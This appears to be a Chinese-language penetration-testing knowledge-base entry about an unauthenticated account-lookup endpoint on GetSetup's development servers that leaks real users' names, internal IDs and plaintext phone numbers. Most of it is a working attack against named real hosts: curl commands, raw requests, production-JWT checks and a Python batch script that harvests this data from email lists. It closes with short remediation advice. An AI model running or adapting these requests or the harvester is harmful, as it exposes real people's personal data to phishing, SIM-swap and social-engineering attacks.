# getsetup 开发环境 /api/auth/check-email 匿名回显生产用户 PII（含明文手机号）

> 关联：生产同接口条目 `getsetup-webapi-check-email-unauth-account-enum`（KB 823）。
> 差异：823 的 phone 实测为 null、只证实 `hasPhone` 状态位；本条在 dev 环境直接拿到**明文手机号**，
> 并证实 dev 与生产共用同一用户库与同一 JWT 签名密钥。开发/测试/staging 子域优先按本条思路打。

## 1. 目标与成因

| 角色 | 主机 |
|---|---|
| 生产门户 / 认证后端 | `https://www.getsetup.com/` · `https://webapi.getsetup.io/` |
| **开发门户 / 认证后端** | `https://www.gsudevelopment.com/` · `https://webapi.gsudevelopment.com/` |
| 开发 GraphQL | `https://graphql-api.services.www.gsudevelopment.com/graphql` |

- 接口：`POST /api/auth/check-email`，本应仅供注册/找回流程内部调用，但**无鉴权、无来源校验、无验证码**。
- 命中时回吐账号资料：`firstName` / `lastName` / 内部 `id` / `hasPassword` / `hasPhone` /
  `isFacebook` / **`phone`（dev 实测为明文号码）** / `country`。
- 根因：dev 部署直接指向生产用户库，且复用了生产 JWT 签名密钥；dev 还额外开放了 GraphQL introspection。

响应结构：

```json
{
  "message": "CHECK_EMAIL_RESULTS",
  "results": {
    "exists": true,
    "firstName": "<FIRST_NAME>",
    "lastName": "<LAST_NAME>",
    "hasPassword": true,
    "hasPhone": true,
    "isFacebook": false,
    "id": "<INTERNAL_USER_ID>",
    "phone": "+<COUNTRY_CODE><PHONE>",
    "country": "US"
  }
}
```

## 2. 前置条件

- 仅需 HTTPS 可达 `webapi.gsudevelopment.com:443`。
- **不需要** Cookie / Token / 账号 / CSRF / 验证码。
- **不需要 Origin 校验**：带 `Origin: https://www.gsudevelopment.com` 或不带都能通。
- 请求体必须是 `application/x-www-form-urlencoded`；JSON 会 `400 Bad Request`。
- 本机若有 TUN / fake-IP / 全局代理，curl 一律加 `--noproxy '*'`，否则会拿到代理拦截页导致误判。

## 3. 三发定标（缺一不可）

### 3.1 阴性基线（不存在的邮箱）

```bash
curl -sk --noproxy '*' \
  -H 'Origin: https://www.gsudevelopment.com' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=zz-none-50442@example.com' \
  --data-urlencode 'country=IN' \
  https://webapi.gsudevelopment.com/api/auth/check-email
```

期望：

```json
{"message":"CHECK_EMAIL_RESULTS","results":{"exists":false,"firstName":null,"lastName":null,"hasPassword":false,"hasPhone":false,"isFacebook":false}}
```

要点：必须同时用一个**平台外的真实邮箱**（如个人公共邮箱）再试一次，若同样 `exists:false`，
才能排除「无条件回显」——实测两者均为 false。

### 3.2 阳性对照（已注册邮箱）

```bash
curl -sk --noproxy '*' \
  -H 'Origin: https://www.gsudevelopment.com' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=<TARGET_EMAIL>' \
  --data-urlencode 'country=IN' \
  https://webapi.gsudevelopment.com/api/auth/check-email
```

实测回显（PII 已脱敏）：

```json
{"message":"CHECK_EMAIL_RESULTS","results":{"exists":true,"firstName":"<FIRST_NAME>","lastName":"<LAST_NAME>","hasPassword":true,"hasPhone":true,"isFacebook":false,"id":"<INTERNAL_USER_ID>","phone":"+<COUNTRY_CODE><PHONE>","country":"US"}}
```

### 3.3 形式校验（避免把「发错格式」当成「接口不可用」）

同一请求体改成 JSON：

```bash
curl -sk --noproxy '*' \
  -H 'Origin: https://www.gsudevelopment.com' \
  -H 'Content-Type: application/json' \
  -d '{"email":"<TARGET_EMAIL>"}' \
  https://webapi.gsudevelopment.com/api/auth/check-email
```

期望 `HTTP 400 Bad Request` → form-encoded 才是有效形式。

### 3.4 原始请求包

```http
POST /api/auth/check-email HTTP/1.1
Host: webapi.gsudevelopment.com
User-Agent: Mozilla/5.0
Origin: https://www.gsudevelopment.com
Content-Type: application/x-www-form-urlencoded

email=<urlencoded-email>&country=IN
```

## 4. 批量：邮箱 → 实名 + 内部 ID + 明文手机号

```python
#!/usr/bin/env python3
# usage: python check_email_batch.py https://webapi.gsudevelopment.com emails.txt
import sys, json, time, urllib.parse, urllib.request

BASE   = sys.argv[1]
ORIGIN = "https://www.gsudevelopment.com"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))  # 强制直连，忽略环境代理

def check(email, country="IN"):
    data = urllib.parse.urlencode({"email": email, "country": country}).encode()
    req = urllib.request.Request(
        BASE + "/api/auth/check-email", data=data, method="POST",
        headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "Origin": ORIGIN,
            "User-Agent": "Mozilla/5.0",
        })
    with OPENER.open(req, timeout=20) as r:
        return r.status, json.loads(r.read().decode())

for line in open(sys.argv[2], encoding="utf-8"):
    email = line.strip()
    if not email:
        continue
    try:
        st, j = check(email)
        res = j.get("results") or {}
        if res.get("exists"):
            print(f"HIT  {email} | {res.get('firstName')} {res.get('lastName')} "
                  f"| id={res.get('id')} | phone={res.get('phone')} | country={res.get('country')}")
        else:
            print(f"MISS {email}")
    except Exception as e:
        print(f"ERR  {email} | {e}")
    time.sleep(2)   # 限速；遇 429 / 连接重置退避 5~10s
```

要点：
- 每条约 2s 间隔，串行；被 429 / 空 `results` / 连接重置打断就退避后再继续。
- 只对授权范围内的邮箱做查询。
- 邮箱来源质量决定命中率：实测 17 条真实邮箱命中 6 条（35%），其中 5 条带明文手机号。

## 5. 关键判据：证明 dev 是生产账号库的副本

单看 `exists:true` 只说明 dev 有账号，不足以证明「泄露生产 PII」。必须补下面三条中的至少两条：

### 5.1 内部 userId 与生产逐字一致

对同一邮箱分别打 dev 与生产的 `check-email`：

```bash
# dev
curl -sk --noproxy '*' -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=<TARGET_EMAIL>' --data-urlencode 'country=IN' \
  https://webapi.gsudevelopment.com/api/auth/check-email

# prod
curl -sk --noproxy '*' -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'email=<TARGET_EMAIL>' --data-urlencode 'country=US' \
  https://webapi.getsetup.io/api/auth/check-email
```

两边 `results.id` 完全相同 ⇒ 同一份用户记录（实测某命中账号一致）。

### 5.2 生产签发的 MEMBER JWT 在 dev GraphQL 通过认证（同一签名密钥）

```http
POST /graphql HTTP/1.1
Host: graphql-api.services.www.gsudevelopment.com
Content-Type: application/json
Cookie: auth._token.local=<生产签发的 MEMBER JWT>

{"query":"{ currentUser { authenticatedUser { id email scopes } } }"}
```

期望 200：

```json
{"data":{"currentUser":{"authenticatedUser":{"id":"<INTERNAL_USER_ID>","email":"<EMAIL>","scopes":["MEMBER"]}}}}
```

说明 dev 与生产共用 JWT 签名密钥（否则验签必失败）。注意：这只能读到 **token 所属账号自己**的数据，
不构成越权读他人。

### 5.3 登录接口的账号存在性对照

```http
POST /api/auth/login HTTP/1.1
Host: webapi.gsudevelopment.com
Content-Type: application/x-www-form-urlencoded

email=<已命中邮箱>&password=<任意错口令>
```

- 已存在账号 → `INVALID_PASSWORD`
- 未注册邮箱 → `USER_NOT_FOUND`

两者语义区分，进一步印证账号库为同一份生产数据。

> 证伪条件：若 dev 是独立测试库，则生产真实邮箱应全部 `exists:false`、且生产 JWT 应被 dev 拒绝。
> 实测两条均不成立 ⇒ dev = 生产库副本。

## 6. 影响

- 匿名「邮箱 → 真实姓名 + 内部 userId + 明文手机号 + 国家」的批量映射，单请求成本极低。
- 内部 `id` 可与其它业务接口的 userId 语义对齐，做横向关联与后续越权尝试。
- 明文手机号可直接用于钓鱼/SIM 换卡/社工，属于高价值 PII。
- dev 开放 introspection + 复用生产 JWT，等于把生产身份体系暴露面扩大到一个防护更弱的域名。
- 仅证明「按已知邮箱查询」，**未证明全量导出**；覆盖面取决于手上邮箱清单的命中率。

## 7. 常见失败原因

1. **全部 `exists:false`**：dev 是独立测试库，或邮箱清单不属于该平台；先用自注册/已知账号做阳性对照。
2. **HTTP 400**：用了 JSON body 或漏 `Content-Type: application/x-www-form-urlencoded`。
3. **返回 HTML / 502 / 代理页**：打错子域（应为 `webapi.gsudevelopment.com`，不是 `www`），或本机代理/TUN 未排除（加 `--noproxy '*'`）。
4. **只回 `exists` 没有字段**：账号走第三方登录（`isFacebook`），或该字段本身为空（`hasPhone:false`、`phone:null`）。
5. **JWT 在 dev GraphQL 被拒**：dev 用了独立密钥（此时 dev 可能仍是独立库，不要声称共用生产身份体系）。

## 8. 修复建议

- dev/staging 禁止指向生产用户库；使用脱敏数据集或按需同步。
- `check-email` 增加会话/CSRF 校验，或改为注册流程内的一次性 nonce。
- 响应只回 `exists` 布尔，绝不回姓名/id/手机号/country。
- 各环境使用独立 JWT 签名密钥，并为 dev 加统一认证网关（Basic/IP 白名单）。
- 关闭 dev 的 GraphQL introspection，对同一来源的账号查询做严格频控。